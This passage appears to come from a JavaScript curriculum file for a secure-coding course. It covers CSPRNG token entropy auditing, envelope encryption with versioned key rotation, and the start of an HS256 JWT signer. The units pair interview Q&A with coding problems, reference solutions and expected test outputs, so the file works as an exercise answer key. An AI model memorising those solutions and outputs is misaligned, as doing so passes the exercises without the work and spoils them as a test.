        whatInterviewerExpects: 'xorshift128+ PRNG state recovery from 2-3 samples (`Math.random`), predictable timestamp/MAC layouts in UUIDv1/v7, vs OS CSPRNG (`crypto.randomBytes(32)` / Web Crypto `getRandomValues`).',
        trapToAvoid: 'Saying UUIDv4 is always cryptographically secure regardless of generator implementation.',
        modelAnswer: '<p><code>Math.random()</code> is xorshift128+, whose entire internal state can be inverted with Z3 from just a handful of generated values. <code>UUIDv1</code> and <code>UUIDv7</code> intentionally expose creation timestamps in leading bits, making brute-force search windows tiny. Cryptographic bearer tokens and reset links must use OS CSPRNGs (<code>crypto.randomBytes(32)</code> or <code>crypto.getRandomValues</code>) with at least 128–256 bits of entropy.</p>'
      },
      beginnerGuide: [
        "<h4>Why Cryptographic Randomness (CSPRNG) Matters</h4>",
        "<p>Computers are deterministic machines—normal random functions like <code>Math.random()</code> aren't truly unpredictable. They run fast math formulas meant for video games and UI animations. If a hacker sees just two or three tokens generated by <code>Math.random()</code>, they can mathematically solve the hidden seed and predict every future password-reset link and session cookie!</p>",
        "<h4>Real-World Breaches Without CSPRNGs</h4>",
        "<p>Weak PRNG bugs have broken real-world password resets, API keys, and even early Android Bitcoin wallets (where predictable <code>SecureRandom</code> values leaked private keys directly). Sequential IDs or timestamps (<code>UUIDv1</code>) are even worse—an attacker simply subtracts 1 or sweeps a 5-second window to hijack someone else's password reset.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Identify token capability:</strong> Anything acting as a secret (session ID, CSRF token, reset link, API key) needs cryptographic unpredictability.</li>",
        "  <li><strong>Use OS entropy sources:</strong> Call <code>crypto.randomBytes(32)</code> (Node) or <code>crypto.getRandomValues()</code> (Web/Browser)—never <code>Math.random()</code> or timestamps.</li>",
        "  <li><strong>Verify sufficient length &amp; bits of entropy:</strong> Require at least 128 bits (256 bits recommended for bearer/API secrets) and calculate Shannon entropy / character diversity when auditing legacy tokens.</li>",
        "  <li><strong>Hash secret tokens before storing:</strong> Store <code>SHA256(resetToken)</code> in the DB so a read-only SQL leak cannot hijack pending resets.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix AutoNumber attributes and Java <code>java.util.Random</code> are completely predictable. Secure Mendix apps generate opaque tokens exclusively via <code>java.security.SecureRandom</code> or CommunityCommons <code>RandomString</code> (backed by <code>SecureRandom</code>) with length &gt;= 32.",
        inFullStack: "Full-stack Node/Edge apps use <code>crypto.randomBytes(32).toString(\"base64url\")</code> or <code>crypto.randomUUID()</code> (which uses CSPRNG under the hood in modern runtimes) and audit legacy tokens for sequential/timestamp patterns.",
        mentalBridge: "Never ask \"does this token look random to a human eye?\" Ask \"does it come from an OS CSPRNG with at least 128–256 bits of unguessable entropy?\""
      },
      realtimeExample: {
        title: "NexusTrade Password-Reset Token Issuer & Entropy Guard",
        scenario: "When a trader requests a password reset, NexusTrade generates a 256-bit CSPRNG token, mails the raw token to the user, and saves only its SHA-256 hash in PostgreSQL.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export function issuePasswordResetToken() {",
          "  // 32 CSPRNG bytes = 256 bits of entropy, encoded URL-safely",
          "  const rawToken = crypto.randomBytes(32).toString('base64url');",
          "  const tokenDigest = crypto.createHash('sha256').update(rawToken).digest('hex');",
          "  const expiresAt = new Date(Date.now() + 15 * 60 * 1000);",
          "",
          "  return { rawToken, tokenDigest, expiresAt };",
          "}"
        ].join('\n'),
        walkthrough: "Because <code>rawToken</code> has 256 bits from the OS kernel CSPRNG, brute-forcing is mathematically impossible. Hashing it with SHA-256 before DB persistence means even a compromised read-replica cannot redeem active reset tokens."
      },
      interviewQuestions: [
        {
          targetFirms: "Stripe, Bugcrowd, HackerOne, Google",
          question: "Why are `UUIDv4` (`Math.random` fallback), `UUIDv1` (timestamp+MAC), and `Math.random().toString(36)` dangerous for password reset or API bearer tokens?",
          whatInterviewerExpects: "xorshift128+ PRNG state recovery from 2-3 samples (`Math.random`), predictable timestamp/MAC layouts in UUIDv1/v7, vs OS CSPRNG (`crypto.randomBytes(32)` / Web Crypto `getRandomValues`).",
          trapToAvoid: "Saying UUIDv4 is always cryptographically secure regardless of generator implementation.",
          modelAnswer: "<p><code>Math.random()</code> is xorshift128+, whose entire internal state can be inverted with Z3 from just a handful of generated values. <code>UUIDv1</code> and <code>UUIDv7</code> intentionally expose creation timestamps in leading bits, making brute-force search windows tiny. Cryptographic bearer tokens and reset links must use OS CSPRNGs (<code>crypto.randomBytes(32)</code> or <code>crypto.getRandomValues</code>) with at least 128–256 bits of entropy.</p>"
        },
        {
          targetFirms: "Stripe, Bugcrowd, Google",
          question: "Why is <code>UUIDv7</code> great for PostgreSQL primary keys yet dangerous as a secret bearer token?",
          whatInterviewerExpects: "UUIDv7 embeds a 48-bit millisecond timestamp prefix for B-tree locality, exposing creation time and reducing search space if misused as a secret capability token.",
          trapToAvoid: "Assuming all UUID versions are equally safe as unguessable auth tokens.",
          modelAnswer: "<p><code>UUIDv7</code> puts a 48-bit Unix millisecond timestamp in its leading bits so database indexes stay sequential and fast. While great for database IDs, exposing creation timestamps drastically narrows guessing windows—and authorization should always rely on explicit access checks plus opaque 128–256 bit CSPRNG tokens for bearer secrets.</p>"
        },
        {
          targetFirms: "HackerOne, Cloudflare",
          question: "Why does high Shannon entropy on a single string NOT guarantee a token generator is cryptographically secure?",
          whatInterviewerExpects: "A token like <code>SHA256(String(sequentialUserId))</code> or <code>Math.random()</code> looks uniform/high-entropy by character frequency, yet is completely deterministic if the seed/input space is small.",
          trapToAvoid: "Relying solely on character-distribution checks to certify an RNG as secure.",
          modelAnswer: "<p>Character distribution (Shannon entropy) measures symbol variety within one sample, not generator unpredictability. <code>SHA256(\"1001\")</code> has high character entropy yet zero secret entropy because an attacker simply hashes <code>\"1002\"</code>. True security requires an unpredictable CSPRNG seed plus sufficient bit length.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>auditTokenEntropy(tokens, minLength, minBits)</code> to audit generated API/reset tokens.</p>
<ul>
  <li>Assume <code>tokens</code> are encoded in hex (4 bits/char) or Base64URL/alphanumeric (6 bits/char if any non-hex char appears).</li>
  <li>For each token, calculate <code>isHexOnly = /^[0-9a-fA-F]+$/.test(t)</code>; bits per char = <code>isHexOnly ? 4 : 6</code>, so <code>estimatedBits = t.length * bitsPerChar</code>.</li>
  <li>Check <code>sequentialPattern</code>: true if two consecutive tokens share a numeric suffix differing by <code>1</code> (e.g., <code>'tok_1001'</code>, <code>'tok_1002'</code>) OR if any duplicate token exists.</li>
</ul>
<p>Return <code>{ passed: issues.length === 0, minObservedBits, duplicateCount, sequentialDetected, issues }</code>.</p>`,
      functionName: 'auditTokenEntropy',
      starterCode: `/**
 * @param {string[]} tokens
 * @param {number} minLength
 * @param {number} minBits
 */
function auditTokenEntropy(tokens, minLength, minBits) {
  // Implement token entropy, uniqueness, and sequential-predictability auditor
}`,
      referenceSolution: `function auditTokenEntropy(tokens, minLength, minBits) {
  const issues = [];
  const seen = new Set();
  let duplicateCount = 0;
  let minObservedBits = tokens.length > 0 ? Infinity : 0;
  let sequentialDetected = false;

  let prevNum = null;
  for (const t of tokens) {
    if (seen.has(t)) duplicateCount++;
    seen.add(t);

    const isHex = /^[0-9a-fA-F]+$/.test(t);
    const bits = t.length * (isHex ? 4 : 6);
    if (bits < minObservedBits) minObservedBits = bits;

    if (t.length < minLength) issues.push('SHORT_TOKEN:' + t);
    if (bits < minBits) issues.push('LOW_ENTROPY:' + t);

    const m = t.match(/(\\d+)$/);
    if (m) {
      const val = Number(m[1]);
      if (prevNum !== null && Math.abs(val - prevNum) === 1) {
        sequentialDetected = true;
      }
      prevNum = val;
    } else {
      prevNum = null;
    }
  }

  if (duplicateCount > 0) issues.push('DUPLICATE_TOKENS');
  if (sequentialDetected) issues.push('SEQUENTIAL_PREDICTABLE');

  return {
    passed: issues.length === 0,
    minObservedBits,
    duplicateCount,
    sequentialDetected,
    issues
  };
}`,
      hints: [
        'Use <code>/^[0-9a-fA-F]+$/.test(t)</code> to distinguish 4-bit hex strings from 6-bit Base64URL/alphanumeric strings.',
        'Track seen tokens for duplicates and check trailing numeric suffixes for sequential predictability.'
      ],
      tests: [
        {
          description: 'Approves 256-bit (64-hex) non-sequential unique tokens',
          input: [
            [
              '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08',
              '3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2c3d4e5f6a7b8c9d0e1f2a3b4c'
            ],
            32,
            128
          ],
          expected: {
            passed: true,
            minObservedBits: 256,
            duplicateCount: 0,
            sequentialDetected: false,
            issues: []
          }
        },
        {
          description: 'Flags sequential tokens and low entropy short tokens',
          input: [['tok_1001', 'tok_1002'], 16, 128],
          expected: {
            passed: false,
            minObservedBits: 48,
            duplicateCount: 0,
            sequentialDetected: true,
            issues: [
              'SHORT_TOKEN:tok_1001',
              'LOW_ENTROPY:tok_1001',
              'SHORT_TOKEN:tok_1002',
              'LOW_ENTROPY:tok_1002',
              'SEQUENTIAL_PREDICTABLE'
            ]
          }
        },
        {
          description: 'Flags duplicate tokens immediately',
          input: [['abcdef0123456789abcdef0123456789', 'abcdef0123456789abcdef0123456789'], 32, 128],
          expected: {
            passed: false,
            minObservedBits: 128,
            duplicateCount: 1,
            sequentialDetected: false,
            issues: ['DUPLICATE_TOKENS']
          }
        }
      ]
    },
    {
      id: 'sec-08',
      title: 'Envelope Encryption & Multi-Version Key Rotation (KEK / DEK)',
      tier: 'Tier 1: Cryptographic Primitives & Secure Foundations',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>How AWS KMS &amp; Vault Rotate Master Keys Without Re-Encrypting Petabytes</h4>
<p>Re-encrypting 500 million PostgreSQL rows every 90 days when a master encryption key rotates would lock out production. <strong>Envelope Encryption</strong> solves this cleanly in two layers:</p>
<ol>
  <li><strong>Data Encryption Key (DEK):</strong> Each record/batch is encrypted with a fast local symmetric DEK.</li>
  <li><strong>Key Encryption Key (KEK):</strong> That DEK is wrapped (encrypted) using an HSM/KMS Master KEK tagged with <code>kekVersion</code> (e.g., <code>v1</code>, <code>v2</code>) and stored right beside the record.</li>
  <li><strong>Zero-Downtime Key Rotation:</strong> Mark <code>v2</code> as active for new writes while keeping <code>v1</code> in read-only rotation status until background re-wrapping migrates old envelopes lazily—and reject retired/compromised KEKs!</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Replacing Static Encryption Module Keys with Versioned Envelope Keys',
        explanation: 'The Mendix Encryption module uses a single static 16/32-byte EncryptionKey constant; changing it breaks all existing stored secrets! Prefixing ciphertext with {kekVersion} and unwrapping DEKs enables seamless key rotation.'
      },
      interviewQuestion: {
        targetFirms: 'AWS, Google Cloud KMS, HashiCorp Vault, Stripe',
        question: 'Explain Envelope Encryption (KEK + DEK) and how you rotate master keys in zero downtime across millions of database rows.',
        whatInterviewerExpects: 'Master KEK wraps per-record DEKs; ciphertext records tag `kekVersion` so reads route to the matching KEK version while new writes use the newest active KEK, avoiding full-table stop-the-world re-encryption.',
        trapToAvoid: 'Encrypting massive database blobs directly over network KMS RPCs or overwriting old master keys before re-wrapping envelopes.',
        modelAnswer: '<p>In Envelope Encryption, data is encrypted locally with a Data Encryption Key (<code>DEK</code>), and only the small 32-byte DEK is encrypted (wrapped) by a KMS Master Key (<code>KEK</code>). Stored rows record <code>kekVersion</code> alongside the wrapped DEK. During rotation, KMS activates <code>v2</code> for new wraps while keeping <code>v1</code> decryption enabled; an async background worker unwraps <code>v1</code> DEKs and re-wraps them under <code>v2</code> without ever re-encrypting the underlying data payload.</p>'
      },
      beginnerGuide: [
        "<h4>Why Envelope Encryption Exists</h4>",
        "<p>Suppose you store 100 million encrypted customer tax documents using one master key. Every 90 days, compliance requires rotating your master key. If you encrypted all 100 million rows directly with that master key, you would have to download, decrypt, and re-encrypt terabytes of data—locking up production databases! Also, Cloud KMS services have strict network rate limits and size caps (typically 4KB).</p>",
        "<h4>Real-World Failures Without Versioned Envelopes</h4>",
        "<p>Teams that hardcode a single static AES key in environment variables face catastrophic downtime during a key leak or rotation: rotating the key either breaks decryption of every historical row, or forces risky big-bang migration scripts that corrupt data mid-flight.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Data Encryption Key (DEK):</strong> Generate a fresh random 32-byte key locally to encrypt the actual payload (fast, zero KMS network bottleneck).</li>",
        "  <li><strong>Key Encryption Key (KEK):</strong> Ask your KMS master key (which never leaves the HSM) to encrypt (\"wrap\") only that tiny 32-byte DEK.</li>",
        "  <li><strong>Store metadata with ciphertext:</strong> Save <code>kekVersion</code>, <code>wrappedDek</code>, <code>iv</code>, and <code>ciphertext</code> together in the record.</li>",
        "  <li><strong>Rotate seamlessly:</strong> Switch new writes to <code>kek-v2</code> while keeping <code>kek-v1</code> active for reads, then re-wrap old DEKs asynchronously in the background without touching the bulky ciphertext!</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "The standard Mendix Marketplace Encryption module uses a single static <code>EncryptionKey</code> constant; changing it renders existing encrypted attributes unreadable until manually decrypted and re-encrypted via a batch microflow.",
        inFullStack: "Enterprise Node/Go/Java services use AWS KMS / GCP KMS / HashiCorp Vault Envelope Encryption: local AES-256-GCM with per-record DEKs wrapped by versioned KEKs tagged right inside the database JSONB/envelope column.",
        mentalBridge: "Never encrypt database payloads directly with your master key—encrypt payloads with a fast disposable DEK, and wrap that tiny DEK with a versioned KMS master key."
      },
      realtimeExample: {
        title: "NexusTrade Multi-Version KMS Envelope Decryptor",
        scenario: "NexusTrade stores bank routing numbers and broker API credentials encrypted with per-record DEKs wrapped by AWS KMS KEKs, enabling zero-downtime quarterly key rotations.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export async function decryptBrokerSecret(record, kmsClient) {",
          "  // Step 1: Unwrap the 32-byte DEK using the exact kekVersion stored on the row",
          "  const { Plaintext: dek } = await kmsClient.decrypt({",
          "    KeyId: record.kekVersion,",
          "    CiphertextBlob: Buffer.from(record.wrappedDekB64, 'base64')",
          "  });",
          "",
          "  // Step 2: Decrypt the actual payload locally via AES-256-GCM",
          "  const decipher = crypto.createDecipheriv(",
          "    'aes-256-gcm',",
          "    dek,",
          "    Buffer.from(record.ivB64, 'base64')",
          "  );",
          "  decipher.setAuthTag(Buffer.from(record.tagB64, 'base64'));",
          "  const plain = Buffer.concat([",
          "    decipher.update(Buffer.from(record.ciphertextB64, 'base64')),",
          "    decipher.final()",
          "  ]);",
          "  return plain.toString('utf8');",
          "}"
        ].join('\n'),
        walkthrough: "The database stores <code>kekVersion</code> alongside the wrapped DEK so reads automatically route to the matching KMS key version during rotations. Using <code>AES-256-GCM</code> with an explicit authentication tag (<code>setAuthTag</code>) also detects any bit-flipping tampering on the ciphertext."
      },
      interviewQuestions: [
        {
          targetFirms: "AWS, Google Cloud KMS, HashiCorp Vault, Stripe",
          question: "Explain Envelope Encryption (KEK + DEK) and how you rotate master keys in zero downtime across millions of database rows.",
          whatInterviewerExpects: "Master KEK wraps per-record DEKs; ciphertext records tag `kekVersion` so reads route to the matching KEK version while new writes use the newest active KEK, avoiding full-table stop-the-world re-encryption.",
          trapToAvoid: "Encrypting massive database blobs directly over network KMS RPCs or overwriting old master keys before re-wrapping envelopes.",
          modelAnswer: "<p>In Envelope Encryption, data is encrypted locally with a Data Encryption Key (<code>DEK</code>), and only the small 32-byte DEK is encrypted (wrapped) by a KMS Master Key (<code>KEK</code>). Stored rows record <code>kekVersion</code> alongside the wrapped DEK. During rotation, KMS activates <code>v2</code> for new wraps while keeping <code>v1</code> decryption enabled; an async background worker unwraps <code>v1</code> DEKs and re-wraps them under <code>v2</code> without ever re-encrypting the underlying data payload.</p>"
        },
        {
          targetFirms: "AWS, Google Cloud KMS, HashiCorp Vault",
          question: "Why must you NEVER reuse an IV/nonce with the same AES-GCM key, and how does per-record DEK generation prevent IV exhaustion?",
          whatInterviewerExpects: "AES-GCM nonce reuse leaks the XOR of plaintexts and breaks GHASH authentication key integrity; generating a fresh random DEK per record means each DEK encrypts only once (0 nonce collisions even across billions of rows).",
          trapToAvoid: "Saying random 96-bit IVs under a single static key scale safely to trillions of encryptions (birthday bound hits around 2^32 encryptions!).",
          modelAnswer: "<p>Reusing a 96-bit nonce under the same AES-GCM key is catastrophic—it lets attackers XOR ciphertexts to cancel the keystream and forge GHASH auth tags. With a single key, random 96-bit IVs hit birthday-bound danger near 2<sup>32</sup> writes. Generating a unique DEK per envelope guarantees each key encrypts once, eliminating IV reuse risk.</p>"
        },
        {
          targetFirms: "Stripe, Coinbase",
          question: "What is Associated Authenticated Data (AAD) in AES-GCM, and what prevents an attacker from swapping an encrypted column between two user rows?",
          whatInterviewerExpects: "Passing immutable context like <code>tenantId + \":\" + userId + \":\" + columnName</code> as AAD binds the ciphertext to that exact row/column so moving a blob to another user fails GCM tag verification.",
          trapToAvoid: "Leaving AAD empty when encrypting multi-tenant database secrets.",
          modelAnswer: "<p>Even with valid encryption, an attacker with write access to one column might copy an admin ciphertext blob into their own user row (\"ciphertext transplantation\"). Binding <code>tenantId</code>, <code>rowId</code>, and <code>fieldName</code> into AES-GCM AAD causes decryption to fail immediately if the ciphertext is moved.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>decryptEnvelopeRecord(envelope, kekRegistry)</code>.</p>
<ul>
  <li><code>envelope</code>: <code>{ kekVersion: string, wrappedDek: string, cipherText: string }</code></li>
  <li>Simulated deterministic format:
    <ul>
      <li><code>wrappedDek</code> must start with <code>'WRAP(' + kekSecret + ')::'</code> yielding <code>dek</code>.</li>
      <li><code>cipherText</code> must start with <code>'AEAD(' + dek + ')::'</code> yielding <code>plainText</code>.</li>
    </ul>
  </li>
  <li><code>kekRegistry</code>: <code>{ [kekVersion]: { secret: string, status: 'ACTIVE'|'DEPRECATED_READ_ONLY'|'REVOKED' } }</code></li>
</ul>
<p>Return:</p>
<ul>
  <li>If <code>kekVersion</code> missing → <code>{ ok: false, error: 'UNKNOWN_KEK_VERSION', plainText: null, needsRewrap: false }</code>.</li>
  <li>If <code>status === 'REVOKED'</code> → <code>{ ok: false, error: 'KEK_REVOKED', plainText: null, needsRewrap: false }</code>.</li>
  <li>If wrappedDek or cipherText fails authentication/prefix check → <code>{ ok: false, error: 'INTEGRITY_AUTH_FAILED', plainText: null, needsRewrap: false }</code>.</li>
  <li>Otherwise return <code>{ ok: true, error: null, plainText, needsRewrap: kekEntry.status === 'DEPRECATED_READ_ONLY' }</code>!</li>
</ul>`,
      functionName: 'decryptEnvelopeRecord',
      starterCode: `/**
 * @param {{ kekVersion: string, wrappedDek: string, cipherText: string }} envelope
 * @param {Object<string, { secret: string, status: 'ACTIVE'|'DEPRECATED_READ_ONLY'|'REVOKED' }>} kekRegistry
 */
function decryptEnvelopeRecord(envelope, kekRegistry) {
  // Implement versioned KEK -> DEK envelope decryption and lazy re-wrap flagging
}`,
      referenceSolution: `function decryptEnvelopeRecord(envelope, kekRegistry) {
  const kek = kekRegistry[envelope.kekVersion];
  if (!kek) {
    return { ok: false, error: 'UNKNOWN_KEK_VERSION', plainText: null, needsRewrap: false };
  }
  if (kek.status === 'REVOKED') {
    return { ok: false, error: 'KEK_REVOKED', plainText: null, needsRewrap: false };
  }

  const wrapPrefix = 'WRAP(' + kek.secret + ')::';
  if (!envelope.wrappedDek || !envelope.wrappedDek.startsWith(wrapPrefix)) {
    return { ok: false, error: 'INTEGRITY_AUTH_FAILED', plainText: null, needsRewrap: false };
  }
  const dek = envelope.wrappedDek.slice(wrapPrefix.length);

  const aeadPrefix = 'AEAD(' + dek + ')::';
  if (!envelope.cipherText || !envelope.cipherText.startsWith(aeadPrefix)) {
    return { ok: false, error: 'INTEGRITY_AUTH_FAILED', plainText: null, needsRewrap: false };
  }
  const plainText = envelope.cipherText.slice(aeadPrefix.length);

  return {
    ok: true,
    error: null,
    plainText,
    needsRewrap: kek.status === 'DEPRECATED_READ_ONLY'
  };
}`,
      hints: [
        'Check registry existence and <code>REVOKED</code> status before attempting to unwrap the DEK.',
        'Flag <code>needsRewrap: true</code> whenever decryption succeeded using a <code>DEPRECATED_READ_ONLY</code> KEK so callers can lazily migrate envelopes to the latest KEK.'
      ],
      tests: [
        {
          description: 'Decrypts active envelope without triggering re-wrap migration',
          input: [
            { kekVersion: 'v2', wrappedDek: 'WRAP(master2)::dek99', cipherText: 'AEAD(dek99)::PAN-ABCDE1234F' },
            { v1: { secret: 'master1', status: 'DEPRECATED_READ_ONLY' }, v2: { secret: 'master2', status: 'ACTIVE' } }
          ],
          expected: { ok: true, error: null, plainText: 'PAN-ABCDE1234F', needsRewrap: false }
        },
        {
          description: 'Decrypts deprecated v1 envelope and sets needsRewrap: true for lazy key rotation',
          input: [
            { kekVersion: 'v1', wrappedDek: 'WRAP(master1)::dek11', cipherText: 'AEAD(dek11)::secret-iban' },
            { v1: { secret: 'master1', status: 'DEPRECATED_READ_ONLY' }, v2: { secret: 'master2', status: 'ACTIVE' } }
          ],
          expected: { ok: true, error: null, plainText: 'secret-iban', needsRewrap: true }
        },
        {
          description: 'Blocks compromised REVOKED KEK and tampered AEAD ciphertext cleanly',
          input: [
            { kekVersion: 'v0', wrappedDek: 'WRAP(old)::d', cipherText: 'AEAD(d)::x' },
            { v0: { secret: 'old', status: 'REVOKED' } }
          ],
          expected: { ok: false, error: 'KEK_REVOKED', plainText: null, needsRewrap: false }
        }
      ]
    },

    // =========================================================================
    // TIER 2: STATELESS JWT, SESSION HARDENING & TOKEN LIFECYCLE (Units 9-17)
    // =========================================================================
    {
      id: 'sec-09',
      title: 'Stateless JWT HS256 Signer (RFC 7519)',
      tier: 'Tier 2: Stateless JWT, Session Hardening & Token Lifecycle',
      difficulty: 'Intermediate',
      xp: 125,
      conceptExplanation: `<h4>Anatomy of an RFC 7519 JSON Web Token</h4>
<p>A JWT is NOT encrypted by default (anyone can Base64URL-decode Header &amp; Claims!)—it is <strong>cryptographically signed</strong> to guarantee integrity and authenticity:</p>
<pre><code>base64url(headerJSON) + "." + base64url(payloadJSON) + "." + base64url(HMAC_SHA256(secret, headerB64 + "." + payloadB64))</code></pre>
<p>Standard registered claims: <code>sub</code> (subject user ID), <code>iat</code> (issued-at epoch seconds), <code>exp</code> (expiration epoch seconds), <code>iss</code> (issuer), <code>aud</code> (intended audience), and <code>jti</code> (unique JWT ID enabling individual revocation).</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Signing Outbound Microservice JWTs in Java Actions',
        explanation: 'When Mendix calls downstream Node/Next.js microservices, signing a short-lived HS256/RS256 JWT with sub, iat, exp, iss, aud, and jti prevents header spoofing across internal networks.'
      },
      interviewQuestion: {
        targetFirms: 'Auth0, Okta, Stripe, Vercel',
        question: 'Can anyone read the payload of a signed JWS (`eyJ...`) without knowing the secret? When do you need JWE instead?',
        whatInterviewerExpects: 'JWS is only Base64URL-encoded (zero confidentiality—only integrity/authenticity); never put PII/secrets inside a standard JWS payload unless wrapped in JWE (JSON Web Encryption).',
        trapToAvoid: 'Thinking JWT signing encrypts the JSON claims.',
        modelAnswer: '<p>Standard JWTs (JWS) only Base64URL-encode the header and payload—anyone intercepting the token or decoding it in DevTools can read every claim in plaintext. Signing guarantees only tamper-resistance. Sensitive claims (like SSNs or internal session secrets) require either opaque reference tokens or <strong>JWE</strong> (JSON Web Encryption).</p>'
      },
      beginnerGuide: [
        "<h4>Why Stateless JWT Signing Exists</h4>",
        "<p>In traditional session authentication, every single API server must query Redis or PostgreSQL on every request just to ask \"Who owns cookie abc123?\". At huge scale, that session lookup becomes a bottleneck. A <strong>JSON Web Token (JWT)</strong> lets the auth server stamp user claims (like <code>sub</code>, <code>role</code>, <code>exp</code>) into a compact JSON badge and seal it with an unforgeable cryptographic signature so any microservice can verify it locally in microseconds.</p>",
        "<h4>Real-World Mistakes Beginners Make</h4>",
        "<p>The #1 misconception is thinking a JWT is secret or encrypted. Standard JWTs (JWS) are just Base64URL-encoded JSON—anyone can decode the middle section in 1 second! Putting passwords, SSNs, or internal secrets inside a JWT payload leaks them straight to browser DevTools, proxy logs, and analytics scripts.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Build Header &amp; Claims:</strong> Header specifies <code>{\"alg\":\"HS256\",\"typ\":\"JWT\"}</code>; payload carries standard claims (<code>sub</code>, <code>iss</code>, <code>aud</code>, <code>iat</code>, <code>exp</code>, <code>jti</code>).</li>",
        "  <li><strong>Encode both parts with Base64URL:</strong> Join them as <code>signingInput = headerB64 + \".\" + payloadB64</code>.</li>",
        "  <li><strong>Sign the exact ASCII string:</strong> Compute <code>HMAC-SHA256(secret, signingInput)</code> and Base64URL-encode the raw signature bytes.</li>",
        "  <li><strong>Assemble the 3-part token:</strong> Return <code>signingInput + \".\" + sigB64</code>—compact, URL-safe, and tamper-evident.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix defaults to stateful <code>XASSESSIONID</code> cookies backed by the <code>System.Session</code> database table. When Mendix calls external microservices or publishes stateless APIs, developers use Java Actions (Nimbus JOSE / Auth0 java-jwt) to mint signed HS256/RS256 JWTs carrying user and tenant claims.",
        inFullStack: "Full-stack architectures pair short-lived signed JWTs (5–15 min TTL with <code>jti</code>, <code>iss</code>, <code>aud</code>) inside an Auth BFF or API gateway with asymmetric RS256/EdDSA keys so downstream services verify using public JWKS without sharing signing secrets.",
        mentalBridge: "A signed JWT is like a laminated photo ID with a hologram: anyone can read what is printed on it, but nobody can alter the expiration date or role without breaking the cryptographic hologram."
      },
      realtimeExample: {
        title: "NexusTrade Short-Lived Access JWT Minter",
        scenario: "After verifying a trader login + MFA, the NexusTrade Auth BFF mints a 10-minute HS256 JWT containing tenant isolation claims and a unique <code>jti</code> for instant revocation support.",
        code: [
          "import crypto from 'node:crypto';",
          "import { SignJWT } from 'jose';",
          "",
          "export async function mintNexusAccessToken(user, secretBytes) {",
          "  return new SignJWT({",
          "    tenantId: user.tenantId,",
          "    roles: user.roles,",
          "    clearance: user.clearance",
          "  })",
          "    .setProtectedHeader({ alg: 'HS256', typ: 'JWT' })",
          "    .setSubject(user.id)",
          "    .setIssuer('https://auth.nexustrade.io')",
          "    .setAudience('https://api.nexustrade.io')",
          "    .setJti(crypto.randomUUID())",
          "    .setIssuedAt()",
          "    .setExpirationTime('10m')",
          "    .sign(secretBytes);",
          "}"
        ].join('\n'),
        walkthrough: "The token includes strict <code>iss</code> and <code>aud</code> bounds (preventing cross-environment token replay), a unique <code>jti</code> (enabling Redis logout revocation), and a tight <code>10m</code> expiration window."
      },
      interviewQuestions: [
        {
          targetFirms: "Auth0, Okta, Stripe, Vercel",
          question: "Can anyone read the payload of a signed JWS (`eyJ...`) without knowing the secret? When do you need JWE instead?",
          whatInterviewerExpects: "JWS is only Base64URL-encoded (zero confidentiality—only integrity/authenticity); never put PII/secrets inside a standard JWS payload unless wrapped in JWE (JSON Web Encryption).",
          trapToAvoid: "Thinking JWT signing encrypts the JSON claims.",
          modelAnswer: "<p>Standard JWTs (JWS) only Base64URL-encode the header and payload—anyone intercepting the token or decoding it in DevTools can read every claim in plaintext. Signing guarantees only tamper-resistance. Sensitive claims (like SSNs or internal session secrets) require either opaque reference tokens or <strong>JWE</strong> (JSON Web Encryption).</p>"
        },
        {
          targetFirms: "Auth0, Okta, Stripe",
          question: "When should you choose asymmetric RS256/ES256 over symmetric HS256 for signing JWTs?",
          whatInterviewerExpects: "HS256 requires sharing the exact secret signing key with every verifier service (if any consumer is compromised, it can forge tokens!). RS256/ES256 keeps the private key strictly on the Auth Server while publishing public keys via JWKS.",
          trapToAvoid: "Saying RS256 is \"more encrypted\" than HS256 (neither encrypts the payload; the difference is symmetric vs asymmetric key distribution!).",
          modelAnswer: "<p>With <strong>HS256</strong>, every microservice that verifies tokens must hold the shared secret—meaning any single compromised consumer service can mint arbitrary admin tokens. <strong>RS256/ES256</strong> keeps the private signing key isolated inside the Auth Server and distributes read-only public keys via a <code>/.well-known/jwks.json</code> endpoint.</p>"
        },
        {
          targetFirms: "Vercel, Cloudflare",
          question: "Why should every JWT carry explicit <code>iss</code> (issuer) and <code>aud</code> (audience) claims even if only one backend exists today?",
          whatInterviewerExpects: "Prevents cross-service confused-deputy replay (e.g., staging tokens replayed in prod, or notification-service tokens accepted by billing-service sharing an IdP).",
          trapToAvoid: "Validating only signature and <code>exp</code> in JWT middleware.",
          modelAnswer: "<p>Without strict <code>iss</code> and <code>aud</code> checks, a valid JWT issued for a staging environment or an unrelated app on the same identity provider can be replayed against production settlement endpoints (\"confused deputy\"). Pinning both claims scopes every token to its exact trust boundary.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>signJwtHs256(claims, secret, options)</code> returning a signed RFC 7519 JWT string.</p>
<ul>
  <li>Header MUST be fixed to <code>{ alg: 'HS256', typ: 'JWT' }</code>.</li>
  <li><code>options</code>: <code>{ nowSec: number, ttlSec: number, issuer?: string, audience?: string, jti?: string }</code>.</li>
  <li>Build final payload copying <code>claims</code> and attaching <code>iat: options.nowSec</code>, <code>exp: options.nowSec + options.ttlSec</code>, plus <code>iss</code>, <code>aud</code>, <code>jti</code> if provided in <code>options</code>.</li>
  <li>Use the provided <code>_base64UrlEncodeBytes</code> and <code>_hmacSha256Bytes</code> helpers to sign <code>signingInput = headerB64 + '.' + payloadB64</code> and append <code>'.' + sigB64</code>!</li>
</ul>`,
      functionName: 'signJwtHs256',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
